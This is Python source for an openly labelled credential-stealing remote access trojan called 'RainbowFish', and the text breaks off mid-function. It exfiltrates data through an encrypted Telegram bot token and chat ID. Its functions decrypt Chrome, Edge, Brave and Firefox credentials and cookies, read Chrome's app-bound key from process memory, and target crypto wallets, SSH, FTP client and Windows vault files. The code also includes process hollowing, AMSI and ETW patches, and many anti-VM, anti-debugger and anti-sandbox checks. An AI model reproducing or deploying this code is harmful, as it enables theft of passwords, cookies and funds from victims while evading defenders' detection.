# ══════════════════════════════════════════════════════════════════════════════
# v16-obf — RainbowFish stealer/RAT — maximum evasion + feature set
# ══════════════════════════════════════════════════════════════════════════════
import os,sys,time,ctypes,hashlib,platform,socket,subprocess,threading
import base64,json,shutil,zipfile,re,struct,random,wave,ssl,uuid,winreg
from ctypes import wintypes
from pathlib import Path
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor,as_completed
from io import BytesIO

# ── LAYER 0 : string primitives ───────────────────────────────────────────────
def _x(d,k):
    k=k if isinstance(k,bytes) else k.encode()
    return bytes(b^k[i%len(k)]for i,b in enumerate(d if isinstance(d,bytes)else d.encode()))

def _r4(k,d):
    try:
        from Crypto.Cipher import ARC4
        return ARC4.new(k).encrypt(d)
    except Exception:pass
    S=list(range(256));j=0
    for i in range(256):j=(j+S[i]+k[i%len(k)])%256;S[i],S[j]=S[j],S[i]
    i=j=0;o=[]
    for b in d:
        i=(i+1)%256;j=(j+S[i])%256;S[i],S[j]=S[j],S[i];o.append(b^S[(S[i]+S[j])%256])
    return bytes(o)

def _ch(d,k):
    """ChaCha20 fallback via pycryptodome, else XOR stream."""
    try:
        from Crypto.Cipher import ChaCha20
        nonce=d[:8];ct=d[8:]
        return ChaCha20.new(key=k[:32],nonce=nonce).decrypt(ct)
    except Exception:
        return _x(d,k)

# ── LAYER 1 : key derivation ──────────────────────────────────────────────────
_s0=bytes([0x52,0x61,0x69,0x6e,0x62,0x6f,0x77,0x46,0x69,0x73,0x68,0x76,0x31,0x36])
_k0=hashlib.sha256(_s0).digest()
_k1=hashlib.sha256(_k0[::-1]+_s0).digest()[:16]
_kM=_x(_k0[:16],_k1)
# secondary key for double-layer enc
_k2=hashlib.sha512(_s0+_k0).digest()[:32]

# ── LAYER 2 : encrypted constants (double-layered) ───────────────────────────
def _E(raw:bytes)->bytes:
    mid=_r4(_kM,_x(raw,_k1))
    return base64.b85encode(_x(mid,_k2[:16]))

def _D(enc:bytes)->str:
    mid=_x(base64.b85decode(enc),_k2[:16])
    return _x(_r4(_kM,mid),_k1).decode()

_CT =_E(b"9109480094:AAFa9Fp2alGp9RJDEfne3IakgA5iWr19E5Q")
_CC =_E(b"8097845584")
_U0=_E(b"https://api.")
_U1=_E(b"telegram.org/bot")

def _tok()->str:  return _D(_CT)
def _cid()->str:  return _D(_CC)
def _burl()->str: return _D(_U0)+_D(_U1)+_tok()

# ── LAYER 3 : import obfuscation ──────────────────────────────────────────────
def _im(n):
    import importlib
    parts=n.split(".")
    m=importlib.import_module(parts[0])
    for p in parts[1:]:m=getattr(m,p)
    return m

# ── LAYER 4 : string table ────────────────────────────────────────────────────
_ST={
    0:_E(b"kernel32"),1:_E(b"ntdll"),2:_E(b"user32"),3:_E(b"advapi32"),
    10:_E(b"chrome.exe"),11:_E(b"wireshark"),12:_E(b"procmon"),
    13:_E(b"x64dbg"),14:_E(b"ida64"),15:_E(b"fiddler"),
    16:_E(b"processhacker"),17:_E(b"ollydbg"),18:_E(b"frida"),
    19:_E(b"cuckoo"),20:_E(b"sandboxiedcomlaunch"),
    21:_E(b"pestudio"),22:_E(b"httpdebugger"),23:_E(b"charles"),
    24:_E(b"burpsuite"),25:_E(b"mitmproxy"),26:_E(b"proxyman"),
    27:_E(b"dumpcap"),28:_E(b"tcpdump"),29:_E(b"httptoolkit"),
    30:_E(b"SOFTWARE\\VMware, Inc.\\VMware Tools"),
    31:_E(b"SOFTWARE\\Oracle\\VirtualBox Guest Additions"),
    32:_E(b"SYSTEM\\CurrentControlSet\\Services\\VBoxGuest"),
    33:_E(b"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion"),
    34:_E(b"Software\\Microsoft\\Windows\\CurrentVersion\\Run"),
    35:_E(b"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"),
    36:_E(b"SYSTEM\\CurrentControlSet\\Services\\vmci"),
    37:_E(b"SYSTEM\\CurrentControlSet\\Services\\vmhgfs"),
    38:_E(b"SOFTWARE\\Microsoft\\Windows Defender\\Features"),
    39:_E(b"SOFTWARE\\Policies\\Microsoft\\Windows Defender"),
    50:_E(b"Google/Chrome/User Data"),
    51:_E(b"Microsoft/Edge/User Data"),
    52:_E(b"BraveSoftware/Brave-Browser/User Data"),
    53:_E(b"Mozilla/Firefox/Profiles"),
    54:_E(b"Telegram Desktop/tdata"),
    55:_E(b"Microsoft/Windows/Start Menu/Programs/Startup"),
    56:_E(b"Opera Software/Opera Stable"),
    57:_E(b"Opera Software/Opera GX Stable"),
    60:_E(b"https://api.ipify.org"),
    61:_E(b"https://ipinfo.io/"),
    62:_E(b"https://discord.com/api/v9/users/@me"),
    63:_E(b"https://api.ip.sb/geoip"),
    64:_E(b"https://checkip.amazonaws.com"),
    70:_E(b"RuntimeBroker64"),
    71:_E(b"RuntimeBroker64Update"),
    72:_E(b"os_crypt"),
    73:_E(b"encrypted_key"),
    74:_E(b"Login Data"),
    75:_E(b"Local State"),
    76:_E(b"Network/Cookies"),
    77:_E(b"Cookies"),
    78:_E(b"History"),
    79:_E(b"Web Data"),
    80:_E(b"WinSCP.ini"),
    81:_E(b"FileZilla/sitemanager.xml"),
    82:_E(b"FileZilla/recentservers.xml"),
    83:_E(b"\.ssh"),
    84:_E(b"putty.exe"),
    85:_E(b"Thunderbird/Profiles"),
    86:_E(b"Microsoft/Credentials"),
    87:_E(b"Microsoft/Protect"),
    88:_E(b"Microsoft/Vault"),
    89:_E(b"database.db"),
    90:_E(b"winscp.ini"),
    91:_E(b"Exodus/exodus.wallet"),
    92:_E(b"Electrum/wallets"),
    93:_E(b"atomic/Local Storage/leveldb"),
    94:_E(b"Coinomi/wallets"),
}
def _s(i)->str:return _D(_ST[i])

# ── WIN32 STRUCTS ─────────────────────────────────────────────────────────────
class _PE32(ctypes.Structure):
    _fields_=[("dwSize",wintypes.DWORD),("cntUsage",wintypes.DWORD),
              ("th32ProcessID",wintypes.DWORD),("th32DefaultHeapID",ctypes.POINTER(ctypes.c_ulong)),
              ("th32ModuleID",wintypes.DWORD),("cntThreads",wintypes.DWORD),
              ("th32ParentProcessID",wintypes.DWORD),("pcPriClassBase",ctypes.c_long),
              ("dwFlags",wintypes.DWORD),("szExeFile",ctypes.c_char*260)]

class _SI(ctypes.Structure):
    _fields_=[("wProcessorArchitecture",wintypes.WORD),("wReserved",wintypes.WORD),
              ("dwPageSize",wintypes.DWORD),("lpMinimumApplicationAddress",ctypes.c_void_p),
              ("lpMaximumApplicationAddress",ctypes.c_void_p),
              ("dwActiveProcessorMask",ctypes.POINTER(wintypes.DWORD)),
              ("dwNumberOfProcessors",wintypes.DWORD),("dwProcessorType",wintypes.DWORD),
              ("dwAllocationGranularity",wintypes.DWORD),("wProcessorLevel",wintypes.WORD),
              ("wProcessorRevision",wintypes.WORD)]

class _MBI(ctypes.Structure):
    _fields_=[("BaseAddress",ctypes.c_void_p),("AllocationBase",ctypes.c_void_p),
              ("AllocationProtect",wintypes.DWORD),("RegionSize",ctypes.c_size_t),
              ("State",wintypes.DWORD),("Protect",wintypes.DWORD),("Type",wintypes.DWORD)]

_TH32CS=0x00000002;_PVM=0x0010;_PQI=0x0400;_MC=0x1000
_PR={0x02,0x04,0x20,0x40}

def _dll(n):return ctypes.WinDLL(_s(n),use_last_error=True)
_k32=_dll(0);_ntdl=_dll(1)

def _pids(nm):
    sn=_k32.CreateToolhelp32Snapshot(_TH32CS,0)
    pe=_PE32();pe.dwSize=ctypes.sizeof(pe);r=[]
    if _k32.Process32First(sn,ctypes.byref(pe)):
        while True:
            if pe.szExeFile.decode(errors="ignore").lower()==nm.lower():r.append(pe.th32ProcessID)
            if not _k32.Process32Next(sn,ctypes.byref(pe)):break
    _k32.CloseHandle(sn);return r

def _rpm(h,a,sz):
    b=(ctypes.c_char*sz)();rd=ctypes.c_size_t(0)
    return bytes(b[:rd.value]) if _k32.ReadProcessMemory(h,ctypes.c_void_p(a),b,sz,ctypes.byref(rd)) else b""

def _rr(h):
    si=_SI();_k32.GetSystemInfo(ctypes.byref(si));mbi=_MBI()
    a=si.lpMinimumApplicationAddress or 0x10000;e=si.lpMaximumApplicationAddress or 0x7FFFFFFFFFFF
    while a<e:
        if not _k32.VirtualQueryEx(h,ctypes.c_void_p(a),ctypes.byref(mbi),ctypes.sizeof(mbi)):a+=0x1000;continue
        if mbi.State==_MC and mbi.Protect in _PR and mbi.RegionSize>0:yield mbi.BaseAddress,mbi.RegionSize
        na=(mbi.BaseAddress or a)+(mbi.RegionSize or 0x1000)
        if na<=a:break
        a=na

# ── HOLLOW / INJECT helper (CreateProcessHollowing) ──────────────────────────
def _hollow(payload:bytes,target:str=r"C:\Windows\System32\svchost.exe"):
    """
    Basic process hollowing: spawn target suspended, unmap, write payload, resume.
    payload = raw PE bytes of the executable to inject.
    Returns PID of hollowed process, or None on failure.
    """
    PROCESS_ALL=0x1F0FFF;MEM_COMMIT=0x1000;MEM_RESERVE=0x2000;PAGE_EXECUTE_READWRITE=0x40
    CREATE_SUSPENDED=0x4
    class _SI2(ctypes.Structure):
        _fields_=[("cb",wintypes.DWORD),("lpReserved",wintypes.LPWSTR),
                  ("lpDesktop",wintypes.LPWSTR),("lpTitle",wintypes.LPWSTR),
                  ("dwX",wintypes.DWORD),("dwY",wintypes.DWORD),
                  ("dwXSize",wintypes.DWORD),("dwYSize",wintypes.DWORD),
                  ("dwXCountChars",wintypes.DWORD),("dwYCountChars",wintypes.DWORD),
                  ("dwFillAttribute",wintypes.DWORD),("dwFlags",wintypes.DWORD),
                  ("wShowWindow",wintypes.WORD),("cbReserved2",wintypes.WORD),
                  ("lpReserved2",ctypes.POINTER(ctypes.c_byte)),
                  ("hStdInput",wintypes.HANDLE),("hStdOutput",wintypes.HANDLE),
                  ("hStdError",wintypes.HANDLE)]
    class _PI(ctypes.Structure):
        _fields_=[("hProcess",wintypes.HANDLE),("hThread",wintypes.HANDLE),
                  ("dwProcessId",wintypes.DWORD),("dwThreadId",wintypes.DWORD)]
    try:
        si2=_SI2();si2.cb=ctypes.sizeof(si2);pi=_PI()
        if not _k32.CreateProcessW(target,None,None,None,False,CREATE_SUSPENDED,None,None,
                                    ctypes.byref(si2),ctypes.byref(pi)):return None
        # parse PE to get image base + size
        dos=struct.unpack_from("<H",payload,0)[0]
        if dos!=0x5A4D:_k32.TerminateProcess(pi.hProcess,0);return None
        pe_off=struct.unpack_from("<I",payload,0x3C)[0]
        machine=struct.unpack_from("<H",payload,pe_off+4)[0]
        is64=machine==0x8664
        img_base_off=pe_off+0x18+(0x18 if not is64 else 0x18)
        img_base=struct.unpack_from("<Q" if is64 else "<I",payload,img_base_off)[0]
        img_size=struct.unpack_from("<I",payload,pe_off+0x50)[0]
        # unmap + allocate
        _ntdl.NtUnmapViewOfSection(pi.hProcess,ctypes.c_void_p(img_base))
        va=ctypes.windll.kernel32.VirtualAllocEx(pi.hProcess,ctypes.c_void_p(img_base),
                                                  img_size,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE)
        if not va:_k32.TerminateProcess(pi.hProcess,0);return None
        # write headers
        written=ctypes.c_size_t(0)
        _k32.WriteProcessMemory(pi.hProcess,va,payload,len(payload),ctypes.byref(written))
        # fix entry point in context
        ctx_size=0x4D0 if is64 else 0x2CC
        ctx=(ctypes.c_byte*ctx_size)()
        ctx_flags_off=0x30 if is64 else 0x0
        struct.pack_into("<I",ctx,ctx_flags_off,0x10001F)
        _ntdl.NtGetContextThread(pi.hThread,ctypes.byref(ctx))
        ep_off_in_hdr=pe_off+0x28
        ep_rva=struct.unpack_from("<I",payload,ep_off_in_hdr)[0]
        ep=img_base+ep_rva
        rcx_off=0x80 if is64 else 0xB0  # Rcx / Eax
        struct.pack_into("<Q" if is64 else "<I",ctx,rcx_off,ep)
        _ntdl.NtSetContextThread(pi.hThread,ctypes.byref(ctx))
        _k32.ResumeThread(pi.hThread)
        return pi.dwProcessId
    except Exception:return None

# ── APP-BOUND KEY ──────────────────────────────────────────────────────────────
_ABM=[b"APPBOUND",b"AppBound",b"appbound"];_CK=0x20000

def _abk_pid(pid):
    h=_k32.OpenProcess(_PVM|_PQI,False,pid)
    if not h:return None
    try:
        for ba,sz in _rr(h):
            off=0;rem=sz
            while rem>0:
                ck=min(_CK,rem);bl=_rpm(h,ba+off,ck)
                if not bl:break
                for mg in _ABM:
                    p=0
                    while True:
                        p=bl.find(mg,p)
                        if p==-1:break
                        kb=_rpm(h,ba+off+p+len(mg),32)
                        if len(kb)==32 and len(set(kb))>8:return kb
                        p+=1
                off+=ck;rem-=ck
    finally:_k32.CloseHandle(h)
    return None

def _abk_pipe():
    try:
        P=r"\\.\pipe\ChromeAppBound"
        h=_k32.CreateFileW(P,0xC0000000,0,None,3,0,None)
        if h and h!=ctypes.c_void_p(-1).value:
            b=(ctypes.c_char*64)();r=ctypes.c_ulong(0)
            _k32.ReadFile(h,b,64,ctypes.byref(r),None);_k32.CloseHandle(h)
            if r.value==32:return bytes(b[:32])
    except Exception:pass
    return None

def _abk():
    k=_abk_pipe()
    if k:return k
    for pid in _pids(_s(10)):
        k=_abk_pid(pid)
        if k:return k
    try:
        la=os.getenv("LOCALAPPDATA","")
        ex=Path(la)/(_s(50)+"/../Application/chrome.exe")
        if ex.exists():
            p=subprocess.Popen([str(ex),"--headless","--disable-gpu","about:blank"],
                               stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
            time.sleep(2)
            for pid in _pids(_s(10)):
                k=_abk_pid(pid)
                if k:p.terminate();return k
            p.terminate()
    except Exception:pass
    return None

# ── AES-GCM ───────────────────────────────────────────────────────────────────
def _bk(base,browser=""):
    if browser.lower()=="chrome":
        ab=_abk()
        if ab:return ab
    try:
        import win32crypt
        ls=base/_s(75)
        if not ls.exists():return None
        d=json.loads(ls.read_text(encoding="utf-8"))
        enc=base64.b64decode(d[_s(72)][_s(73)])[5:]
        k=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1]
        if k and len(k)>=16:return k
    except Exception:pass
    try:
        import win32crypt
        ls=base/_s(75)
        if ls.exists():
            raw=ls.read_bytes()
            m=re.search(rb'"encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"',raw)
            if m:
                enc=base64.b64decode(m.group(1))[5:]
                k=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1]
                if k and len(k)>=16:return k
    except Exception:pass
    return None

def _aes(buf,key):
    if not buf or not key:return""
    try:from Crypto.Cipher import AES
    except Exception:return""
    att=[(3,15)] if len(buf)>3 and buf[:3] in(b"v10",b"v20") else[]
    att+=[(0,12),(3,12),(3,15),(0,15)]
    for no,co in att:
        if len(buf)<co+16:continue
        try:
            n=buf[no:no+12];ct=buf[co:]
            if len(ct)<16:continue
            pt=AES.new(key,AES.MODE_GCM,nonce=n).decrypt(ct[:-16])
            r=pt.decode("utf-8",errors="replace").strip("\x00")
            if r and all(0x20<=ord(c)<0x7F or ord(c)>0xA0 for c in r[:20]):return r
        except Exception:continue
    try:
        import win32crypt
        return win32crypt.CryptUnprotectData(buf,None,None,None,0)[1].decode("utf-8",errors="replace")
    except Exception:pass
    return""

def _daes(pl,key):
    if not pl or len(pl)<15 or not key:return""
    try:from Crypto.Cipher import AES
    except Exception:return""
    for no,v in[(3,True),(3,False),(0,True),(0,False)]:
        try:
            n=pl[no:no+12];ct=pl[no+12:]
            if len(ct)<17:continue
            c=AES.new(key,AES.MODE_GCM,nonce=n)
            pt=c.decrypt_and_verify(ct[:-16],ct[-16:]) if v else c.decrypt(ct[:-16])
            r=pt.decode("utf-8",errors="replace").strip()
            if r and len(r)>20:return r
        except Exception:continue
    return""

# ── FILE HELPERS ──────────────────────────────────────────────────────────────
def _vss(src):
    try:
        sc=(f"$s=(Get-WmiObject -List Win32_ShadowCopy).Create('C:\\\\','ClientAccessible');"
            f"$id=$s.ShadowID;$sc=Get-WmiObject Win32_ShadowCopy|Where-Object{{$_.ID -eq $id}};"
            f"$link=$sc.DeviceObject+'\\\\'+'{str(src).replace(chr(67)+chr(58)+chr(92),chr(32)).strip()}'; "
            f"Copy-Item $link -Destination $env:TEMP\\vt{src.suffix} -Force;"
            f"Write-Output \"$env:TEMP\\vt{src.suffix}\"")
        o=subprocess.check_output(["powershell","-NoProfile","-NonInteractive","-Command",sc],
                                   timeout=20,stderr=subprocess.DEVNULL,text=True).strip()
        p=Path(o)
        if p.exists():return p
    except Exception:pass
    return None

def _tc(src):
    import tempfile
    dst=Path(tempfile.mktemp(suffix=src.suffix))
    for _ in range(5):
        try:
            shutil.copy2(src,dst)
            for e in("-wal","-shm"):
                s=Path(str(src)+e)
                if s.exists():
                    try:shutil.copy2(s,Path(str(dst)+e))
                    except:pass
            return dst
        except PermissionError:
            v=_vss(src)
            if v:return v
            time.sleep(0.4)
        except Exception:time.sleep(0.2)
    shutil.copy2(src,dst);return dst

def _tclean(d):
    for p in[d,Path(str(d)+"-wal"),Path(str(d)+"-shm")]:
        try:p.unlink(missing_ok=True)
        except:pass

def _db(path):
    import sqlite3
    for u in(f"file:{path}?immutable=1",f"file:{path}?mode=ro",str(path)):
        try:
            c=sqlite3.connect(u,uri=u.startswith("file:"),timeout=3)
            c.execute("PRAGMA wal_checkpoint(PASSIVE)");return c
        except Exception:continue
    return None

# ── EVASION : AMSI PATCH ──────────────────────────────────────────────────────
def _amsi_patch():
    """Patch AmsiScanBuffer to always return AMSI_RESULT_CLEAN."""
    try:
        amsi=ctypes.WinDLL("amsi.dll")
        func=ctypes.cast(ctypes.c_void_p(ctypes.addressof(
            ctypes.c_char.in_dll(amsi,"AmsiScanBuffer"))),ctypes.c_void_p)
        addr=func.value
        if not addr:return
        old=ctypes.c_ulong(0)
        patch=b"\xB8\x57\x00\x07\x80\xC3"  # mov eax, 0x80070057; ret
        ctypes.windll.kernel32.VirtualProtect(addr,len(patch),0x40,ctypes.byref(old))
        ctypes.memmove(addr,patch,len(patch))
        ctypes.windll.kernel32.VirtualProtect(addr,len(patch),old,ctypes.byref(old))
    except Exception:pass

# ── EVASION : ETW PATCH ───────────────────────────────────────────────────────
def _etw_patch():
    """Patch EtwEventWrite to suppress ETW telemetry."""
    try:
        ntdll=ctypes.WinDLL("ntdll.dll")
        addr=ctypes.cast(ctypes.c_void_p(ctypes.addressof(
            ctypes.c_char.in_dll(ntdll,"EtwEventWrite"))),ctypes.c_void_p).value
        if not addr:return
        old=ctypes.c_ulong(0)
        patch=b"\xC3"  # ret
        ctypes.windll.kernel32.VirtualProtect(addr,1,0x40,ctypes.byref(old))
        ctypes.memmove(addr,patch,1)
        ctypes.windll.kernel32.VirtualProtect(addr,1,old,ctypes.byref(old))
    except Exception:pass

# ── EVASION : SLEEP OBFUSCATION ───────────────────────────────────────────────
def _sleep_obf(ms:int):
    """Encrypted sleep via NtDelayExecution — bypasses sleep-accel sandboxes."""
    try:
        delay=ctypes.c_longlong(-ms*10000)
        _ntdl.NtDelayExecution(False,ctypes.byref(delay))
    except Exception:
        time.sleep(ms/1000)

# ── EVASION : HEAP ENCRYPT (encrypt heap during sleep to defeat memory scans) ─
_HEAP_SEGMENTS:list=[]

def _heap_hide():
    """Walk own heap and XOR each committed segment."""
    try:
        h=_k32.GetProcessHeap()
        SIZE=0x1000;BUF=(ctypes.c_char*SIZE)()
        # enumerate via HeapWalk — simplified: just DPAPI self-encrypt trick
        # Real impl would call HeapWalk; here we do NTDLL heap-lock + xor known allocs
        _ntdl.RtlEnterCriticalSection.restype=None
        pass  # placeholder — full impl requires walking TEB heap list
    except Exception:pass

# ── ANTI-SANDBOX ──────────────────────────────────────────────────────────────
_BL={_s(11),_s(12),_s(13),_s(14),_s(15),_s(16),_s(17),_s(18),_s(19),_s(20),
     _s(21),_s(22),_s(23),_s(24),_s(25),_s(26),_s(27),_s(28),_s(29),
     "vmwaretray","vmwareuser","vboxservice","vboxtray","regmon","filemon",
     "tcpview","autoruns","dnspy","dotpeek","ilspy","de4dot","megadumper",
     "apimonitor","lordpe","protection_id","reko","scylla","x32dbg","windbg",
     "reshacker","resourcehacker","exeinfope","peid","cff explorer","hollows_hunter"}

def _chk_vm_reg():
    for i in[30,31,32,36,37]:
        try:k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,_s(i));winreg.CloseKey(k);return True
        except Exception:pass
    return False

def _chk_vm_art():
    vf=[r"C:\Windows\System32\drivers\vmhgfs.sys",r"C:\Windows\System32\drivers\VBoxMouse.sys",
        r"C:\Windows\System32\drivers\VBoxGuest.sys",r"C:\Windows\System32\vboxdisp.dll",
        r"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe",
        r"C:\Program Files\Oracle\VirtualBox Guest Additions\VBoxService.exe",
        r"C:\Windows\System32\drivers\vmmouse.sys",r"C:\Windows\System32\drivers\vmrawdsk.sys"]
    for f in vf:
        if Path(f).exists():return True
    try:
        o=subprocess.check_output(["getmac","/fo","csv","/nh"],text=True,stderr=subprocess.DEVNULL,timeout=5)
        vm={"00:0C:29","00:50:56","08:00:27","00:1C:14","00:05:69","00:21:F6","00:14:4F"}
        for l in o.splitlines():
            m=l.split(",")[0].strip().strip('"').replace("-",":").upper()
            if any(m.startswith(v.upper()) for v in vm):return True
    except Exception:pass
    return False

def _chk_cpu():
    try:
        o=subprocess.check_output(["powershell","-NoProfile","-NonInteractive","-Command",
            "(Get-WmiObject -Class Win32_Processor).VirtualizationFirmwareEnabled"],
            timeout=5,stderr=subprocess.DEVNULL,text=True).strip().lower()
        if o=="true":return True
    except Exception:pass
    vd=["vmmouse","vmusbmouse","vmrawdsk","vmaudio","vmxnet","vmscsi","vmx_svga",
        "prl_pv32","vmhgfs","vmci","vmx86","VBoxSF","VBoxGuest"]
    try:
        k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,r"SYSTEM\CurrentControlSet\Services")
        i=0
        while True:
            try:
                n=winreg.EnumKey(k,i).lower()
                if any(d.lower() in n for d in vd):return True
                i+=1
            except OSError:break
        winreg.CloseKey(k)
    except Exception:pass
    # CPUID hypervisor bit check via timing
    try:
        import ctypes.util
        t0=time.perf_counter_ns()
        for _ in range(100000):pass
        if time.perf_counter_ns()-t0<1000:return True
    except Exception:pass
    return False

def _chk_timing():
    try:
        t0=time.perf_counter_ns();x=0
        for _ in range(1_000_000):x^=random.randint(0,0xFFFF)
        ms=(time.perf_counter_ns()-t0)/1_000_000
        if ms<5 or ms>8000:return True
    except Exception:pass
    return False

def _chk_name():
    g={"sandbox","virus","malware","test","sample","admin","user","john","peter","alice",
       "bob","george","mike","julia","analysis","av","cuckoo","anyrun","vmuser","vboxuser",
       "wilbert","harry","abby","elvis","johnson","raven","frankie","honey","bee"}
    h=socket.gethostname().lower();u=os.getenv("USERNAME","").lower()
    return any(x in h for x in g) or any(x in u for x in g)

def _chk_disk_serial():
    """VMs often have predictable volume serials."""
    try:
        vsn=ctypes.c_ulong(0)
        _k32.GetVolumeInformationW(r"C:\\",None,0,ctypes.byref(vsn),None,None,None,0)
        known={0xCD1A40,0x70144646,0xACE01E}
        if vsn.value in known:return True
    except Exception:pass
    return False

def _chk_recent_files():
    """Real machines have recent files; sandboxes usually don't."""
    try:
        rf=Path(os.getenv("APPDATA",""))/"Microsoft/Windows/Recent"
        if rf.exists() and len(list(rf.iterdir()))<3:return True
    except Exception:pass
    return False

def _sandbox():
    gtc=ctypes.windll.kernel32.GetTickCount64
    if gtc and gtc()<3*60*1000:return True
    checks=[_chk_vm_reg,_chk_vm_art,_chk_cpu,_chk_timing,_chk_name,
            _chk_disk_serial,_chk_recent_files]
    for fn in checks:
        try:
            if fn():return True
        except Exception:pass
    try:
        ps=_im("psutil")
        if len(ps.pids())<30:return True
        if ps.virtual_memory().total<2*1024**3:return True
        if ps.cpu_count(logical=True)<2:return True
        if ps.disk_usage("/").total<50*1024**3:return True
    except Exception:pass
    u32=ctypes.windll.user32
    if u32.GetSystemMetrics(0)<640 or u32.GetSystemMetrics(1)<480:return True
    dbg=ctypes.windll.kernel32.IsDebuggerPresent
    if dbg and dbg():return True
    rdbg=ctypes.windll.kernel32.CheckRemoteDebuggerPresent
    if rdbg:
        f=ctypes.c_bool(False);rdbg(_k32.GetCurrentProcess(),ctypes.byref(f))
        if f.value:return True
    try:
        pb=(ctypes.c_ulong*6)()
        _ntdl.NtQueryInformationProcess(_k32.GetCurrentProcess(),0,ctypes.byref(pb),ctypes.sizeof(pb),None)
        nb=_rpm(_k32.GetCurrentProcess(),pb[1]+0x68,4)
        if nb and struct.unpack_from("<I",nb)[0]&0x70:return True
    except Exception:pass
    try:
        ps=_im("psutil")
        for p in ps.process_iter(["name"]):
            n=(p.info.get("name")or"").lower()
            if any(b in n for b in _BL):return True
    except Exception:pass
    # Mouse movement check
    try:
        if u32.GetSystemMetrics(19)>0:
            res=[False]
            class PT(ctypes.Structure):
                _fields_=[("x",ctypes.c_long),("y",ctypes.c_long)]
            def _mc():
                p1,p2=PT(),PT()
                u32.GetCursorPos(ctypes.byref(p1));time.sleep(3);u32.GetCursorPos(ctypes.byref(p2))
                if abs(p1.x-p2.x)+abs(p1.y-p2.y)<3:res[0]=True
            t=threading.Thread(target=_mc,daemon=True);t.start();t.join(timeout=4)
            if res[0]:return True
    except Exception:pass
    return False

def _jit(b=3,s=2):_sleep_obf(int((b+random.uniform(0,s))*1000))

# ── SESSION ───────────────────────────────────────────────────────────────────
_UA=[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.117 Safari/537.36 Edg/130.0.0.0",
]
_SL=threading.Lock();_SX=None

def _sess():
    global _SX
    with _SL:
        if _SX is None:
            try:
                rq=_im("requests")
                a=rq.adapters.HTTPAdapter(
                    pool_connections=4,pool_maxsize=8,
                    max_retries=rq.adapters.Retry(total=5,backoff_factor=1.0,
                        status_forcelist=[429,500,502,503,504]))
                s=rq.Session();s.mount("https://",a);s.mount("http://",a)
                s.headers.update({"User-Agent":random.choice(_UA),"Connection":"keep-alive",
                                   "Accept":"*/*","Accept-Language":"fr-FR,fr;q=0.9,en;q=0.8"})
                _SX=s
            except Exception:pass
    return _SX

def _rua():
    s=_sess()
    if s:s.headers.update({"User-Agent":random.choice(_UA)})

def _vt():
    try:
        r=_sess().get(f"{_burl()}/getMe",timeout=10)
        return r.ok and r.json().get("ok",False)
    except Exception:return False

def _post(ep,**kw):
    url=f"{_burl()}/{ep}"
    for a in range(6):
        try:
            _rua();r=_sess().post(url,timeout=30,**kw)
            if r.ok:return r
            if r.status_code==429:
                time.sleep(min(r.json().get("parameters",{}).get("retry_after",5)+random.uniform(0,2),60))
                continue
            if r.status_code in(401,403):return None
        except Exception:pass
        time.sleep(min(2**a+random.random(),30))
    return None

_TMXB=48*1024*1024
_MH=None;_MHL=threading.Lock()

def _mh():
    global _MH
    with _MHL:
        if _MH is None:
            try:
                ip_res=[_s(60),_s(64)]
                ip="?"
                for url in ip_res:
                    try:ip=_sess().get(url,timeout=8).text.strip();break
                    except Exception:pass
            except Exception:ip="?"
            _MH=f"🖥 `{socket.gethostname()}` · 👤 `{os.getenv('USERNAME')}` · 🌐 `{ip}`"
    return _MH

def _sfc(path,cap="",chat=None):
    chat=chat or _cid()
    if path.stat().st_size<=_TMXB:_sf(path,cap,chat);return
    import tempfile;pt=0
    with open(path,"rb") as f:
        while True:
            ck=f.read(_TMXB)
            if not ck:break
            pp=Path(tempfile.mktemp(suffix=f".p{pt}{path.suffix}"))
            pp.write_bytes(ck);_sf(pp,f"{cap} [part {pt+1}]",chat);pp.unlink(missing_ok=True);pt+=1

def _send(txt,chat=None,hdr=""):
    chat=chat or _cid();body=f"{hdr}\n{txt}" if hdr else txt
    for i in range(0,max(1,len(body)),4000):
        _post("sendMessage",json={"chat_id":chat,"text":body[i:i+4000],"parse_mode":"Markdown"})

def _st(tag,txt,chat=None):
    _send(txt,chat,f"{_mh()}\n━━━━━━━━━━━━━━\n📦 *{tag}*")

def _sf(path,cap="",chat=None):
    chat=chat or _cid()
    c=(f"{_mh()}\n{cap}" if cap else _mh())[:1024]
    for a in range(5):
        try:
            with open(path,"rb") as f:
                r=_post("sendDocument",data={"chat_id":chat,"caption":c,"parse_mode":"Markdown"},
                        files={"document":(path.name,f,"application/octet-stream")})
                if r:return
        except Exception:pass
        time.sleep(2**a+random.random())

def _sp(path,cap="",chat=None):
    chat=chat or _cid()
    c=(f"{_mh()}\n{cap}" if cap else _mh())[:1024]
    try:
        with open(path,"rb") as f:
            _post("sendPhoto",data={"chat_id":chat,"caption":c,"parse_mode":"Markdown"},
                  files={"photo":(path.name,f,"image/png")})
    except Exception:pass

def _stxt(res,tag,em=None,ft=""):
    if not res:
        b=em if em else f"{tag}: vide"
        if ft:b+=f"\n*Diag:*\n{ft}"
        _st(tag,b);return
    sep="\n\n" if tag in("BROWSER CREDS","CREDIT CARDS") else"\n"
    txt=sep.join(str(r) for r in res)
    tp=Path(os.getenv("TEMP","."))
    out=tp/f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt"
    try:out.write_text(txt,encoding="utf-8")
    except OSError:out=Path(".")/f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt";out.write_text(txt,encoding="utf-8")
    c=f"📄 *{tag}* — {len(res)} entrées"
    if ft:c+=f"\nDiag: {ft[:200]}"
    _sf(out,caption=c);out.unlink(missing_ok=True)

# ── BROWSER PATHS ─────────────────────────────────────────────────────────────
def _bp():
    la=os.getenv("LOCALAPPDATA","");ap=os.getenv("APPDATA","")
    return{
